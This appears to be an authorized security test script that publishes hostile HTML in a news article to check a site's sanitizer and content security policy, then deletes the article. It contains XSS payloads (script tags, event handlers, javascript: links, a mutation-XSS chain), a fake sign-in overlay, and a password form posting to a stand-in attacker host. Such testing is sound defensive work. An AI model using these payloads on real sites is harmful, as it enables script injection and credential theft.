// News body (item 3, 8): hostile Tiptap HTML sent raw by i.fedorenko (news.manage), read as the stored (sanitized) body
// by another person's browser, and — by route interception — a hostile answer, to see what the page's CSP really enforces
// and whether a news body could draw an overlay or a fake form over the cabinet.
import { launch, person, open, say, second, go, sleep, state, store, made, short, site, evil } from './lib.mjs';
open('03-news');
const browser = await launch();
const author = await person(browser, 'i.fedorenko');
const cats = (await author.api.get('/api/v1/news-categories')).json ?? [];
const category = cats[0]?.code ?? cats[0]?.id ?? 'general';
say('categories', cats.map(c => c.code ?? c.id).join(','), '→', category);
const p = "__pwn('news')";
const body =
    `<h2>s3c-news</h2><p>text</p>`
    + `<script>${p}</script>`
    + `<img src="x" onerror="${p}"><img src="https://outside.example/track.png"><img src="/media/../../etc" srcset="https://outside.example/a 1x">`
    + `<svg onload="${p}"><a xlink:href="javascript:${p}">s</a></svg>`
    + `<a href="javascript:${p}">js link</a><a href="${evil}/land">outside</a><a href="/documents">inside</a>`
    + `<p style="position:fixed;inset:0;z-index:2147483647;background:#c00;opacity:.85;width:100vw;height:100vh">FAKE SIGN-IN</p>`
    + `<p style="text-align:right;width:50%;min-width:9999px;color:red;behavior:url(x);expression:alert(1)">styled</p>`
    + `<div data-type="gallery"><img src="/media/00000000-0000-0000-0000-000000000000" data-full="${evil}/secret.png"></div>`
    + `<iframe src="${evil}/land"></iframe><form action="${evil}/f"><input name=password></form><base href="${evil}/">`
    + `<math><mtext><table><mglyph><style><img src=x onerror=${p}></style>`;
const draft = await author.api.post('/api/v1/news', { title: 's3c-news-' + Date.now(), summary: 's3c probe', body, category, isPinned: false, publish: false, removeCover: false, allowComments: false });
say('draft', draft.status, draft.code, short(draft.text, 160));
const id = draft.json?.id ?? draft.json; made('news', 'ORG', id, 'i.fedorenko');
const edit = (await author.api.get(`/api/v1/news/${id}`)).json ?? {};
const stored = edit.bodyHtml ?? edit.body ?? '';
say('stored body (sanitized):', short(stored, 900));

// Publish briefly, render as author and as another person, measure overlay/script, then unpublish + delete.
const pub = await author.api.put(`/api/v1/news/${id}`, { title: edit.title, summary: edit.summary, body, category, isPinned: false, publish: true, removeCover: false, allowComments: true });
say('published', pub.status, pub.code);
const slug = (await author.api.get(`/api/v1/news/${id}`)).json?.slug ?? id;
async function render(who, label) {
    const page = await who.context.newPage();
    await go(page, `/news/${slug}`, 2500);
    const m = await page.evaluate(() => {
        const prose = document.querySelector('[class*=prose]') || document.querySelector('article') || document.body;
        const tags = {}; const bad = []; const overlays = [];
        for (const e of prose.querySelectorAll('*')) { tags[e.localName] = (tags[e.localName] ?? 0) + 1;
            if (/^(script|iframe|form|base|object|embed|style|math)$/.test(e.localName)) bad.push(e.outerHTML.slice(0, 120));
            for (const a of e.attributes) if (/^on/i.test(a.name)) bad.push(`${e.localName} ${a.name}`);
            const s = getComputedStyle(e); if ((s.position === 'fixed' || s.position === 'absolute') && e.getBoundingClientRect().width > innerWidth / 2) overlays.push(`${e.localName} ${s.position} ${Math.round(e.getBoundingClientRect().width)}x${Math.round(e.getBoundingClientRect().height)}`);
        }
        const imgs = [...prose.querySelectorAll('img')].map(i => `${i.getAttribute('src')} full=${i.getAttribute('data-full')} srcset=${i.getAttribute('srcset') ?? ''}`);
        const links = [...prose.querySelectorAll('a')].map(a => `[${a.textContent.slice(0, 20)}] ${a.getAttribute('href')} t=${a.target} rel=${a.rel}`);
        const styled = [...prose.querySelectorAll('[style]')].map(e => e.getAttribute('style'));
        const click = document.elementFromPoint(innerWidth / 2, 300); return { tags, bad, overlays, imgs, links, styled, topAtCentre: click && (click.tagName + ' ' + (click.className || '').toString().slice(0, 30)) };
    });
    say(label, 'tags', m.tags); say(label, 'bad', m.bad); say(label, 'overlays', m.overlays, 'top at centre', m.topAtCentre);
    say(label, 'imgs', m.imgs); say(label, 'links', m.links); say(label, 'styled', m.styled);
    await page.screenshot({ path: `/out/03-${label}.png` });
    const got = who.seen.take();
    say(label, 'dialogs', got.dialogs, 'errors', got.errors, 'outside', got.outside, 'violations(enforce)', [...new Set(got.violations.filter(v => v.o === 'enforce').map(v => v.d + ' ' + v.b))]);
    await page.close();
}
await render(author, 'author');
const reader = await person(browser, 't.ostapenko');
await render(reader, 'reader');

// Hostile answer on the news page: does the CSP enforce, and can an inline style (style-src-attr 'unsafe-inline') overlay?
const page = await reader.context.newPage();
const hostile = `<div class="over" style="position:fixed;inset:0;background:#c00;z-index:2147483647">OVERLAY</div>`
    + `<script>${p}</script><img src=x onerror=${p}><img src="https://outside.example/x.png"><iframe src="${evil}/land"></iframe>`
    + `<form action="${evil}/f"><input name=password></form><a id=hj href="javascript:${p}">j</a>`;
await page.route(/\/api\/v1\/news\/[^/?]+(\?|$)/, async route => {
    if (route.request().method() !== 'GET') return route.continue();
    const r = await route.fetch(); const j = await r.json().catch(() => null);
    if (j && (j.bodyHtml !== undefined || j.body !== undefined)) { if ('bodyHtml' in j) j.bodyHtml = hostile; j.body = hostile; j.bodyFormat = 'Html'; }
    await route.fulfill({ response: r, body: JSON.stringify(j) });
});
await go(page, `/news/${slug}`, 2500);
const ov = await page.evaluate(() => { const o = document.querySelector('.over'); if (!o) return 'no overlay element'; const r = o.getBoundingClientRect(); return { size: `${Math.round(r.width)}x${Math.round(r.height)}`, covers: document.elementFromPoint(innerWidth/2, 300) === o, pos: getComputedStyle(o).position }; });
say('hostile news answer: overlay', ov);
let got = reader.seen.take();
say('hostile news: dialogs', got.dialogs, '| enforced', [...new Set(got.violations.filter(v => v.o === 'enforce').map(v => v.d))], '| outside', got.outside);
await page.close();

const un = await author.api.put(`/api/v1/news/${id}`, { title: edit.title, summary: edit.summary, body, category, isPinned: false, publish: false, removeCover: false, allowComments: true });
const del = await author.api.del(`/api/v1/news/${id}`);
say('unpublished', un.status, 'deleted', del.status);
if (del.status < 300) { state.made = state.made.filter(m => m.id !== id); store(); }
await author.keep(); await reader.keep(); await browser.close();
